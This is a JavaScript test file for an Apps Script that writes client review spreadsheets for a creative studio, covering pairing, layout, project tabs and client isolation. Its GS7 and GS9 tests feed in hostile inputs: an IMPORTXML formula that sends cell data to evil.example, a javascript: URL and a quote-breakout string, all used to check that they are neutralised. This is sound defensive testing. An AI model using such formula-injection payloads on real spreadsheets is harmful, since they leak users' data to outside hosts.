/* The client's review sheet, as the Creative Studio writes it (build p84): tools/studio-sheet.gs, ONE Apps Script for every
 * client's spreadsheet, run here against stand-in spreadsheets. The payloads are the worker's own shape
 * (tests/studio-clientnotify-worker.mjs holds the worker to it). No Google, no network.
 *   GS1 the connection is paired once: the first claim keeps the key; after that a wrong key, or none, writes nothing
 *   GS2 connecting a blank sheet lays it out: Overview, Project template and Guide; the empty first tab goes; a second
 *       set-up changes nothing
 *   GS3 the first write makes the project's tab from the sheet's own template: one column a piece, the artwork as a picture,
 *       the links as links, the team's rows left alone
 *   GS4 a later write changes the same cells; what the team typed stays; a new piece takes the next free column; a renamed
 *       tab is still the project's tab
 *   GS5 the Overview holds one row a piece across projects; the team's columns stay; the example goes when real work arrives
 *   GS6 another project gets its own tab; two with one title do not collide; another client's sheet is its own
 *   GS7 what a client typed is written as text, never as a formula; an address that is not https is not linked;
 *       a body that is not the Studio's, or a sheet that cannot be opened, writes nothing
 * Run: node tests/studio-sheet-script-test.mjs */
import fs from 'node:fs'; import vm from 'node:vm';
const SRC = fs.readFileSync(new URL('../tools/studio-sheet.gs', import.meta.url), 'utf8');
let pass = 0, fail = 0;
const t = async (name, fn) => { try { await fn(); pass++; console.log('  ok   ' + name); } catch (e) { fail++; console.log('  FAIL ' + name + '\n       ' + String((e && e.stack) || e).split('\n').slice(0, 3).join('\n       ')); } };
const eq = (a, b, m) => { if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error((m || 'not equal') + ': ' + JSON.stringify(a) + ' !== ' + JSON.stringify(b)); };
const ok = (v, m) => { if (!v) throw new Error(m || 'expected true'); };

/* stand-in spreadsheets: a cell is {t:'value'|'text'|'formula', v, link}; formatting calls are accepted and forgotten */
function google() {
  const books = {}; let nextId = 100; const props = {};
  const chain = base => { const p = new Proxy(base, { get: (o, k) => (k in o ? o[k] : () => p) }); return p; };
  const mkBook = (id, title) => {
    const sheets = [];
    const mkSheet = (name, index) => {
      const sh = { name, id: nextId++, cells: new Map(), meta: {} };
      const put = (r, c, cell) => { if (cell == null || (cell.t !== 'formula' && cell.v === '' && !cell.link)) sh.cells.delete(r + ',' + c); else sh.cells.set(r + ',' + c, cell); };
      const get = (r, c) => sh.cells.get(r + ',' + c);
      const api = { _: sh,
        getSheetId: () => sh.id, getName: () => sh.name, setName(n) { sh.name = n; return api; }, getMaxRows: () => 1000, getMaxColumns: () => 26,
        getLastRow: () => Math.max(0, ...Array.from(sh.cells.keys()).map(k => +k.split(',')[0])), getLastColumn: () => Math.max(0, ...Array.from(sh.cells.keys()).map(k => +k.split(',')[1])),
        getRange(r, c, nr = 1, nc = 1) { return chain({
          setValue(v) { put(r, c, { t: 'value', v }); return this; },
          setValues(vs) { vs.forEach((row, i) => row.forEach((v, j) => put(r + i, c + j, { t: 'value', v }))); return this; },
          setRichTextValue(x) { put(r, c, { t: 'text', v: x.text, link: x.link || '' }); return this; },
          setRichTextValues(xs) { xs.forEach((row, i) => row.forEach((x, j) => put(r + i, c + j, { t: 'text', v: x.text, link: x.link || '' }))); return this; },
          setFormula(f) { put(r, c, { t: 'formula', v: f }); return this; },
          clearContent() { for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) sh.cells.delete((r + i) + ',' + (c + j)); return this; },
          getValues() { const out = []; for (let i = 0; i < nr; i++) { const row = []; for (let j = 0; j < nc; j++) { const x = get(r + i, c + j); row.push(x && x.t !== 'formula' ? x.v : ''); } out.push(row); } return out; },
          getValue() { const x = get(r, c); return x && x.t !== 'formula' ? x.v : ''; },
          createFilter() { return chain({}); } }); },
        deleteRow(n) { const next = new Map(); for (const [k, v] of sh.cells) { const [r, c] = k.split(',').map(Number); if (r === n) continue; next.set((r > n ? r - 1 : r) + ',' + c, v); } sh.cells = next; },
        copyTo(book) { const cp = book._mk('Copy of ' + sh.name); for (const [k, v] of sh.cells) cp._.cells.set(k, Object.assign({}, v)); return cp; },
        addDeveloperMetadata(k, v) { sh.meta[k] = String(v); return api; }, protect() { return chain({}); }, setConditionalFormatRules() {} };
      const p = new Proxy(api, { get: (o, k) => (k in o ? o[k] : () => undefined) });
      if (index == null || index >= sheets.length) sheets.push(p); else sheets.splice(index, 0, p);
      return p;
    };
    const ss = { _mk: mkSheet, _sheets: sheets, getId: () => id, getName: () => title, getUrl: () => 'https://docs.google.com/spreadsheets/d/' + id + '/edit',
      getSheets: () => sheets.slice(), getSheetByName: n => sheets.find(s => s._.name === n) || null, insertSheet: (n, i) => mkSheet(n, i),
      deleteSheet(s) { sheets.splice(sheets.indexOf(s), 1); }, setActiveSheet(s) { ss._active = s; }, moveActiveSheet(pos) { const s = ss._active; sheets.splice(sheets.indexOf(s), 1); sheets.splice(pos - 1, 0, s); },
      createDeveloperMetadataFinder() { let key = '', val = null; const f = { withKey(k) { key = k; return f; }, withValue(v) { val = String(v); return f; }, find: () => sheets.filter(s => s._.meta[key] !== undefined && (val == null || s._.meta[key] === val)).map(s => ({ getLocation: () => ({ getSheet: () => s }) })) }; return f; } };
    mkSheet('Sheet1'); books[id] = ss; return ss;
  };
  const builder = make => { const b = chain({ build: () => make() }); return b; };
  const rich = () => { const x = { text: '', link: '' }; const b = { setText(s) { x.text = String(s); return b; }, setLinkUrl(u) { x.link = u; return b; }, build: () => x }; return b; };
  const ctx = vm.createContext({
    SpreadsheetApp: { openById(id) { if (!books[id]) throw new Error('Requested entity was not found.'); return books[id]; }, newConditionalFormatRule: () => builder(() => ({ rule: 1 })), newDataValidation: () => builder(() => ({ validation: 1 })), newRichTextValue: rich,
      WrapStrategy: { WRAP: 'WRAP', CLIP: 'CLIP', OVERFLOW: 'OVERFLOW' }, BorderStyle: { SOLID: 'SOLID', SOLID_MEDIUM: 'SOLID_MEDIUM' }, CopyPasteType: { PASTE_DATA_VALIDATION: 'dv', PASTE_FORMAT: 'fmt' } },
    PropertiesService: { getScriptProperties: () => ({ getProperty: k => (k in props ? props[k] : null), setProperty(k, v) { props[k] = String(v); } }) },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    Utilities: { formatDate: () => '15 Dec 2026, 3:42 pm' },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: s => ({ text: s, setMimeType() { return this; } }) } });
  vm.runInContext(SRC, ctx);
  const post = body => JSON.parse(vm.runInContext('doPost', ctx)({ postData: { contents: JSON.stringify(body) } }).text);
  return { books, mkBook, props, post };
}
const cell = (sh, r, c) => sh._.cells.get(r + ',' + c) || { t: '', v: '', link: '' };
const at = (sh, r, c) => cell(sh, r, c).v;
const rowOf = (sh, label) => { for (let r = 1; r <= 80; r++) if (at(sh, r, 1) === label) return r; throw new Error('no row labelled ' + label + ' on ' + sh._.name); };
const val = (sh, label, col) => at(sh, rowOf(sh, label), col);
const names = b => b._sheets.map(s => s._.name);

const KEY = 'k'.repeat(40);
const LAYOUT = [
  { t: 'The piece', rows: [{ l: 'Creative' }, { l: 'Platform' }, { l: 'Shared with the client' }, { l: 'Status', team: 1, k: 'status' }, { l: 'Go-live date', team: 1, k: 'date' }] },
  { t: 'The artwork', rows: [{ l: 'Artwork', k: 'image' }, { l: 'Artwork version' }, { l: 'Client decision on the artwork', k: 'decision' }, { l: 'Client comments on the artwork', k: 'long' }] },
  { t: 'Copy', rows: [{ l: 'Copy first shown', k: 'long' }, { l: 'Client decision on the copy', k: 'decision' }, { l: 'Changes the client asked for', k: 'long' }, { l: 'Updated copy', k: 'long' }, { l: 'Client decision on the updated copy', k: 'decision' }] },
  { t: 'Links', rows: [{ l: 'Open the artwork', k: 'link' }, { l: 'Open in the Creative Studio', k: 'link' }, { l: 'Live post link', team: 1 }] },
  { t: 'Client sign-off', rows: [{ l: 'Client lead', team: 1, k: 'check' }, { l: 'Final sign-off', team: 1, k: 'check' }] },
  { t: 'For the Studio', rows: [{ l: 'Studio reference', k: 'ref' }] }];
const ART = id => 'https://worker.example/sheet/art?a=' + id + '&v=v1&s=abc';
const piece = (id, title, over, o) => ({ id, cells: Object.assign({ 'Creative': title, 'Platform': 'Facebook 1:1', 'Shared with the client': '12 Dec 2026', 'Artwork': ART(id), 'Artwork version': 'Version 1, 1080 x 1080 px',
  'Client decision on the artwork': 'Awaiting client', 'Client comments on the artwork': '', 'Copy first shown': title + ' copy', 'Client decision on the copy': 'Awaiting client', 'Changes the client asked for': '', 'Updated copy': '',
  'Client decision on the updated copy': '', 'Open the artwork': ART(id), 'Open in the Creative Studio': 'https://example.test/#sp=p1&sa=' + id, 'Studio reference': id }, over || {}),
  o: Object.assign({ image: ART(id), creative: title, platform: 'Facebook 1:1', version: '1', decision: 'Awaiting client', waiting: 'Client', replied: '', by: '', comment: '', shared: '12 Dec 2026', link: 'https://example.test/#sp=p1&sa=' + id }, o || {}) });
const body = (sheet, pid, title, pieces, extra) => Object.assign({ v: 2, key: KEY, sheet, client: 'Minerals Council of Australia', project: { id: pid, title, campaign: 'National' }, tab: title, heading: 'Minerals Council of Australia: ' + title, layout: LAYOUT, pieces }, extra || {});
const OV_TOP = 8, OV_REF = 17;
const ovRow = (ov, id) => { for (let r = OV_TOP; r < 60; r++) if (at(ov, r, OV_REF) === id) return r; return 0; };

console.log('studio-sheet-script-test (one script fills every client\'s review sheet: an Overview, a tab a project, a column a piece, the artwork shown)');
const G = google(); const S1 = G.mkBook('SS1', 'MCA - Creative Studio review'); let tab = null; let ov = null;
await t('GS1: the connection is paired once: the first claim keeps the key; then a wrong key, or none, writes nothing', async () => {
  eq(G.post(body('SS1', 'p1', 'Too early', [piece('a1', 'x')])), { ok: false, error: 'not paired' }, 'before pairing nothing is written');
  eq(G.post({ v: 2, claim: 'short' }).ok, false, 'a short key is not a key');
  eq(G.post({ v: 2, claim: KEY }), { ok: true, claimed: true }); eq(G.props.STUDIO_KEY, KEY);
  eq(G.post({ v: 2, claim: KEY }), { ok: true, claimed: true }, 'the same claim again is fine');
  eq(G.post({ v: 2, claim: 'z'.repeat(40) }), { ok: false, error: 'already paired' }, 'another key cannot take the connection over'); eq(G.props.STUDIO_KEY, KEY);
  eq(G.post(body('SS1', 'p1', 'Locked out', [piece('a1', 'x')], { key: 'wrong' })), { ok: false, error: 'wrong key' }); eq(G.post(body('SS1', 'p1', 'No key', [piece('a1', 'x')], { key: undefined })).error, 'wrong key');
  eq(names(S1), ['Sheet1'], 'nothing was written'); eq(G.post({ v: 2, key: KEY, ping: true }), { ok: true, hub: true });
});
await t('GS2: connecting a blank sheet lays it out: Overview, Project template, Guide; the empty first tab goes; twice changes nothing', async () => {
  const r = G.post({ v: 2, key: KEY, sheet: 'SS1', setup: true, client: 'Minerals Council of Australia', layout: LAYOUT }); eq([r.ok, r.url, r.title], [true, 'https://docs.google.com/spreadsheets/d/SS1/edit', 'MCA - Creative Studio review'], JSON.stringify(r));
  eq(names(S1), ['Overview', 'Project template', 'Guide']); ov = S1.getSheetByName('Overview'); const tp = S1.getSheetByName('Project template');
  eq(at(ov, 1, 1), 'Minerals Council of Australia'); eq([at(ov, 7, 1), at(ov, 7, 2), at(ov, 7, 6), at(ov, 7, 7), at(ov, 7, 13), at(ov, 7, OV_REF)], ['Project', 'Artwork', 'Client decision', 'Waiting on', 'Status', 'Studio reference']);
  eq(cell(ov, 5, 1).t, 'formula', 'the counts are formulas, so they follow the rows');
  const labels = []; LAYOUT.forEach(s => { labels.push(s.t); s.rows.forEach(x => labels.push(x.l)); });
  eq(labels.map((l, i) => at(tp, 4 + i, 1)), labels, 'the template\'s sections and rows, in order from row 4');
  tp._.cells.set(rowOf(tp, 'Client lead') + ',1', { t: 'value', v: 'Dee' });   // the team makes the template theirs
  eq(G.post({ v: 2, key: KEY, sheet: 'SS1', setup: true, client: 'Minerals Council of Australia', layout: LAYOUT }).ok, true); eq(names(S1), ['Overview', 'Project template', 'Guide'], 'a second set-up adds nothing');
  eq(at(tp, rowOf(tp, 'Dee'), 1), 'Dee', 'and does not undo what the team changed');
  const p = G.post({ v: 2, key: KEY, sheet: 'SS1', ping: true }); eq([p.ok, p.title], [true, 'MCA - Creative Studio review']);
});
await t('GS3: the first write makes the project\'s tab from the sheet\'s own template: a column a piece, the artwork a picture, the links links', async () => {
  const r = G.post(body('SS1', 'p1', 'Fuel tax review', [piece('a1', 'Myth post'), piece('a2', 'Jobs post', { 'Artwork': 'Copy only: no artwork', 'Open the artwork': '' }, { image: '' })])); eq(r.ok, true, JSON.stringify(r)); eq(r.pieces, 2);
  tab = S1.getSheetByName('Fuel tax review'); ok(tab, names(S1).join()); ok(new RegExp('/d/SS1/edit#gid=' + tab.getSheetId() + '$').test(r.url), r.url); eq(names(S1)[0], 'Overview');
  eq([at(tab, 1, 1), at(tab, 2, 1)], ['Minerals Council of Australia: Fuel tax review', 'National']);
  eq([val(tab, 'Creative', 2), val(tab, 'Creative', 3)], ['Myth post', 'Jobs post']); eq(val(tab, 'Studio reference', 3), 'a2'); eq(val(tab, 'Client decision on the copy', 2), 'Awaiting client');
  const art = cell(tab, rowOf(tab, 'Artwork'), 2); eq([art.t, art.v], ['formula', '=IMAGE("' + ART('a1') + '")'], 'the artwork is shown in the cell');
  eq(cell(tab, rowOf(tab, 'Artwork'), 3), { t: 'text', v: 'Copy only: no artwork', link: '' }, 'a piece with no artwork says so');
  eq(at(tab, rowOf(tab, 'Artwork') - 1, 1), 'The artwork', 'the picture is in its own row, under the section\'s heading'); eq(at(tab, rowOf(tab, 'Artwork') - 1, 2), '', 'and the heading row holds nothing');
  eq(cell(tab, rowOf(tab, 'Open the artwork'), 2), { t: 'text', v: 'Open the artwork', link: ART('a1') }); eq(at(tab, rowOf(tab, 'Open the artwork'), 3), '', 'no artwork, no link');
  eq(cell(tab, rowOf(tab, 'Open in the Creative Studio'), 2).link, 'https://example.test/#sp=p1&sa=a1');
  eq([val(tab, 'Status', 2), val(tab, 'Live post link', 2), val(tab, 'Dee', 2)], ['', '', ''], 'the team\'s rows are left for the team'); eq(at(tab, rowOf(tab, 'Dee'), 1), 'Dee', 'the tab is a copy of this sheet\'s template');
});
await t('GS4: a later write changes the same cells; what the team typed stays; a new piece takes the next free column; a renamed tab is still the tab', async () => {
  const set = (label, col, v) => tab._.cells.set(rowOf(tab, label) + ',' + col, { t: 'value', v });
  set('Status', 2, 'Live'); set('Live post link', 2, 'https://client.example/post'); set('Dee', 2, true); set('Creative', 4, 'A column the team added by hand'); tab.setName('Fuel tax - renamed by Laura');
  const r = G.post(body('SS1', 'p1', 'Fuel tax review', [piece('a1', 'Myth post', { 'Client decision on the copy': 'Changes requested (Morgan, 12 Dec)', 'Changes the client asked for': 'Morgan, 12 Dec (v1, change requested): softer', 'Status': 'Off', 'Live post link': 'x' }),
    piece('a2', 'Jobs post'), piece('a3', 'Royalties post')])); eq(r.ok, true, JSON.stringify(r)); eq(names(S1).filter(n => /Fuel/.test(n)), ['Fuel tax - renamed by Laura'], 'no second tab');
  eq(val(tab, 'Client decision on the copy', 2), 'Changes requested (Morgan, 12 Dec)'); ok(/softer/.test(val(tab, 'Changes the client asked for', 2)));
  eq([val(tab, 'Status', 2), val(tab, 'Live post link', 2), val(tab, 'Dee', 2)], ['Live', 'https://client.example/post', true], 'what the team typed stays, even when a write names those rows');
  eq(val(tab, 'Creative', 4), 'A column the team added by hand', 'the team\'s own column is not taken');
  eq([val(tab, 'Creative', 5), val(tab, 'Studio reference', 5)], ['Royalties post', 'a3'], 'the new piece is in the next free column'); eq(val(tab, 'Creative', 3), 'Jobs post');
  eq(cell(tab, rowOf(tab, 'Artwork'), 3).v, '=IMAGE("' + ART('a2') + '")', 'a piece that gains artwork shows it');
});
await t('GS5: the Overview holds one row a piece; the team\'s columns stay; the example goes when real work arrives', async () => {
  const r1 = ovRow(ov, 'a1'), r3 = ovRow(ov, 'a3'); eq([r1, ovRow(ov, 'a2'), r3], [8, 9, 10]);
  eq(cell(ov, r1, 1), { t: 'text', v: 'Fuel tax review', link: 'https://docs.google.com/spreadsheets/d/SS1/edit#gid=' + tab.getSheetId() }, 'the project name opens its tab');
  eq(cell(ov, r1, 2).v, '=IMAGE("' + ART('a1') + '")'); eq([at(ov, r1, 3), at(ov, r1, 4), at(ov, r1, 5), at(ov, r1, 6), at(ov, r1, 7), at(ov, r1, 11)], ['Myth post', 'Facebook 1:1', '1', 'Awaiting client', 'Client', '12 Dec 2026']);
  eq(cell(ov, r1, 12), { t: 'text', v: 'Open in Studio', link: 'https://example.test/#sp=p1&sa=a1' }); eq(at(ov, 5, 10), '15 Dec 2026, 3:42 pm', 'when the Studio last wrote is said');
  ov._.cells.set(r1 + ',13', { t: 'value', v: 'Live' }); ov._.cells.set(r1 + ',16', { t: 'value', v: 'Boosted from Monday' });
  const S3 = G.mkBook('SS3', 'Example book'); G.post({ v: 2, key: KEY, sheet: 'SS3', setup: true, client: 'X', layout: LAYOUT }); const o3 = S3.getSheetByName('Overview'); S3.insertSheet('Example - Golden Opportunity');
  o3._.cells.set('8,3', { t: 'value', v: 'An example row' }); o3._.cells.set('8,' + OV_REF, { t: 'value', v: 'example-1' }); o3._.cells.set('9,' + OV_REF, { t: 'value', v: 'example-2' });
  eq(G.post(body('SS3', 'q1', 'Real work', [piece('r1', 'Real piece')])).ok, true); eq(names(S3), ['Overview', 'Real work', 'Project template', 'Guide'], 'the example tab is gone, the project sits after the Overview');
  eq([ovRow(o3, 'example-1'), ovRow(o3, 'example-2'), ovRow(o3, 'r1')], [0, 0, 8], 'and so are the example rows');
  eq(G.post(body('SS1', 'p1', 'Fuel tax review', [piece('a1', 'Myth post', null, { decision: 'Approved', waiting: 'No one', replied: '14 Dec 2026', by: 'Morgan', comment: 'Lovely.' }), piece('a2', 'Jobs post'), piece('a3', 'Royalties post')])).ok, true);
  eq([ovRow(ov, 'a1'), ovRow(ov, 'a3')], [r1, r3], 'a piece keeps its row'); eq([at(ov, r1, 6), at(ov, r1, 7), at(ov, r1, 8), at(ov, r1, 9), at(ov, r1, 10)], ['Approved', 'No one', '14 Dec 2026', 'Morgan', 'Lovely.']);
  eq([at(ov, r1, 13), at(ov, r1, 16)], ['Live', 'Boosted from Monday'], 'the team\'s status and notes stay');
});
await t('GS6: another project gets its own tab; two with one title do not collide; another client\'s sheet is its own', async () => {
  eq(G.post(body('SS1', 'p2', 'Royalties', [piece('b1', 'One')])).ok, true); eq(G.post(body('SS1', 'p3', 'Royalties', [piece('c1', 'Two')])).ok, true);
  eq(names(S1).filter(n => /Royalties/.test(n)).sort(), ['Royalties', 'Royalties (2)']); eq(ovRow(ov, 'b1'), 11); eq(ovRow(ov, 'c1'), 12);
  eq(G.post(body('SS1', 'p2', 'Royalties', [piece('b1', 'One again')])).ok, true); eq(names(S1).length, 6); eq(val(S1.getSheetByName('Royalties'), 'Creative', 2), 'One again');
  const S2 = G.mkBook('SS2', 'Hands Off Our Fuel - Creative Studio review');
  const r = G.post(body('SS2', 'h1', 'Petition push', [piece('h1a', 'Sign the petition')], { client: 'Hands Off Our Fuel', heading: 'Hands Off Our Fuel: Petition push' })); eq(r.ok, true, JSON.stringify(r));
  eq(names(S2), ['Overview', 'Petition push', 'Project template', 'Guide'], 'a sheet written before it was set up is laid out on the way'); eq(at(S2.getSheetByName('Overview'), 1, 1), 'Hands Off Our Fuel');
  eq(ovRow(S2.getSheetByName('Overview'), 'h1a'), 8); eq(ovRow(ov, 'h1a'), 0, 'and nothing of it reaches the other client\'s sheet');
});
await t('GS7: what a client typed is text, never a formula; a non-https address is not linked; a strange body or an unknown sheet writes nothing', async () => {
  const evil = '=IMPORTXML("https://evil.example/?"&A1,"//a")';
  eq(G.post(body('SS1', 'p1', 'Fuel tax review', [piece('a1', '=HYPERLINK("https://evil.example","Myth post")', { 'Changes the client asked for': evil, 'Artwork': 'javascript:alert(1)', 'Open the artwork': 'http://plain.example/a.png', 'Open in the Creative Studio': 'https://example.test/"&A1&"' }, { comment: evil, image: 'http://plain.example/a.png', link: 'javascript:alert(1)' })])).ok, true);
  const c = cell(tab, rowOf(tab, 'Changes the client asked for'), 2); eq([c.t, c.v], ['text', evil], 'the words are kept as the client typed them, as text'); eq(cell(tab, rowOf(tab, 'Creative'), 2).t, 'text');
  eq(cell(tab, rowOf(tab, 'Artwork'), 2), { t: 'text', v: 'javascript:alert(1)', link: '' }, 'only an https address becomes a picture'); eq(at(tab, rowOf(tab, 'Open the artwork'), 2), '', 'or a link');
  ok(!/"&A1&"/.test(JSON.stringify(cell(tab, rowOf(tab, 'Open in the Creative Studio'), 2))) || cell(tab, rowOf(tab, 'Open in the Creative Studio'), 2).t === 'text', 'a quote in an address cannot break out of anything');
  const r = ovRow(ov, 'a1'); eq([cell(ov, r, 10).t, at(ov, r, 10)], ['text', evil]); ok(cell(ov, r, 2).t !== 'formula', 'no picture from a plain http address'); eq(cell(ov, r, 12).link, '');
  for (const sh of S1._sheets) for (const [k, x] of sh._.cells) ok(x.t !== 'formula' || /^=(IMAGE\("https:\/\/worker\.example\/[^"]*"\)|COUNT)/.test(x.v), 'an unexpected formula at ' + sh._.name + ' ' + k + ': ' + x.v);
  const before = names(S1).length; eq(G.post({ v: 2, key: KEY, hello: 1 }).ok, false); eq(G.post({ v: 2, key: KEY, sheet: 'SS1', project: { id: 'x' } }).ok, false); eq(names(S1).length, before);
  eq(G.post(body('NOPE', 'p9', 'Nowhere', [piece('z1', 'Z')])), { ok: false, error: 'cannot open the sheet' });
});
await t('GS8: p88: the script writes only a blank sheet or one it laid out, and says it checked; a sheet with other work is left exactly as it was', async () => {
  const CAL = G.mkBook('CAL', 'A content calendar'); const ph = CAL.getSheetByName('Sheet1'); ph.setName('Phase 1'); ph._.cells.set('1,1', { t: 'value', v: 'Date' }); ph._.cells.set('2,1', { t: 'value', v: '1 Dec' });
  const ov2 = CAL.insertSheet('Overview'); ov2._.cells.set('1,1', { t: 'value', v: 'their own overview' });   // a tab named like ours is not enough
  const snap = () => JSON.stringify(CAL._sheets.map(x => [x._.name, Array.from(x._.cells.entries())]));
  const was = snap();
  eq(G.post({ v: 2, key: KEY, sheet: 'CAL', setup: true, guard: true, client: 'MCA', layout: LAYOUT }), { ok: false, guarded: true, error: 'not a studio sheet' }, 'set-up refused');
  eq(G.post(body('CAL', 'p1', 'Fuel tax review', [piece('a1', 'Myth post')])), { ok: false, guarded: true, error: 'not a studio sheet' }, 'a write refused too');
  eq(snap(), was, 'not one cell or tab changed');
  const NEW = G.mkBook('NEW', 'Hands Off Our Fuel - Creative Studio review');
  const r = G.post({ v: 2, key: KEY, sheet: 'NEW', setup: true, guard: true, client: 'MCA', campaign: 'Hands Off Our Fuel', layout: LAYOUT }); eq([r.ok, r.guarded], [true, true], JSON.stringify(r)); eq(names(NEW), ['Overview', 'Project template', 'Guide']);
  const again = G.post({ v: 2, key: KEY, sheet: 'SS1', setup: true, guard: true, client: 'MCA', layout: LAYOUT }); eq([again.ok, again.guarded], [true, true], 'a sheet the Studio laid out is the Studio\'s');
  const w = G.post(body('SS1', 'p1', 'Fuel tax review', [piece('a1', 'Myth post')])); eq([w.ok, w.guarded], [true, true]);
});
await t('GS9: p88: a new sheet wears the client\'s brand: its logo in the header of the Overview, the template and the Guide, the campaign as the title; an address that is not https is never drawn', async () => {
  const LOGO = 'https://worker.example/sheet/logo?n=mca&k=wordmark&c=hoof&v=abc&s=' + 'f'.repeat(32);
  const BR = G.mkBook('BR', 'Hands Off Our Fuel - Creative Studio review');
  const r = G.post({ v: 2, key: KEY, sheet: 'BR', setup: true, guard: true, client: 'Minerals Council of Australia', campaign: 'Hands Off Our Fuel', brand: { primary: '#123B5D', accent: '#C9A227', font: 'Montserrat', logo: LOGO }, layout: LAYOUT });
  eq(r.ok, true, JSON.stringify(r)); eq(names(BR), ['Overview', 'Project template', 'Guide']);
  const o = BR.getSheetByName('Overview'), tp = BR.getSheetByName('Project template'), gd = BR.getSheetByName('Guide');
  eq(cell(o, 1, 1), { t: 'formula', v: '=IMAGE("' + LOGO + '",1)' }, 'the logo heads the Overview');
  eq(at(o, 1, 3), 'Hands Off Our Fuel', 'the campaign is the title'); ok(/Minerals Council of Australia/.test(at(o, 2, 3)), 'the client under it: ' + at(o, 2, 3));
  eq(at(o, 7, 17), 'Studio reference', 'the header row is where the script looks for it');
  eq(cell(tp, 1, 2), { t: 'formula', v: '=IMAGE("' + LOGO + '",1)' }, 'the template carries the logo, so every project tab does');
  eq(at(tp, 1, 1), 'Project', 'and keeps its title cell for the project\'s name');
  eq(cell(gd, 1, 1), { t: 'formula', v: '=IMAGE("' + LOGO + '",1)' }); eq(at(gd, 1, 2), 'How to read this sheet');
  G.post(body('BR', 'p1', 'Fuel tax review', [piece('a1', 'Myth post')], { brand: { logo: LOGO } })); const tab = BR.getSheetByName('Fuel tax review');
  eq(cell(tab, 1, 2).v, '=IMAGE("' + LOGO + '",1)', 'a project tab made from the template has the logo'); eq(at(tab, 1, 1), 'Minerals Council of Australia: Fuel tax review');
  const BAD = G.mkBook('BAD', 'x'); G.post({ v: 2, key: KEY, sheet: 'BAD', setup: true, guard: true, client: 'MCA', brand: { primary: 'red;', logo: 'http://evil.example/x.png' }, layout: LAYOUT });
  const bo = BAD.getSheetByName('Overview'); eq(at(bo, 1, 1), 'MCA', 'no logo drawn from an address that is not https: the client\'s name instead');
  ok(!JSON.stringify(Array.from(bo._.cells.values())).includes('evil.example'), 'the address is nowhere in the sheet');
});
await t('GS10: the Guide tells the team about Google\'s one-time "Allow access", so the logo and the artwork pictures show', async () => {
  const AA = G.mkBook('AA', 'Allow access check'); eq(G.post({ v: 2, key: KEY, sheet: 'AA', setup: true, guard: true, client: 'MCA', layout: LAYOUT }).ok, true);
  const gd = AA.getSheetByName('Guide'); const rows = []; for (let r = 1; r <= 40; r++) rows.push([at(gd, r, 1), at(gd, r, 2)]);
  const row = rows.find(x => /Allow access/.test(x[1] || ''));
  ok(row, 'a Guide row names Allow access: ' + JSON.stringify(rows.filter(x => x[0])));
  ok(/once/i.test(row[1]) && /desktop/i.test(row[1]) && /#REF!/.test(row[0] + row[1]), 'it says once, in a desktop browser, and what the cell shows until then: ' + JSON.stringify(row));
});
console.log('\n' + pass + ' passed, ' + fail + ' failed');
process.exit(fail ? 1 : 0);
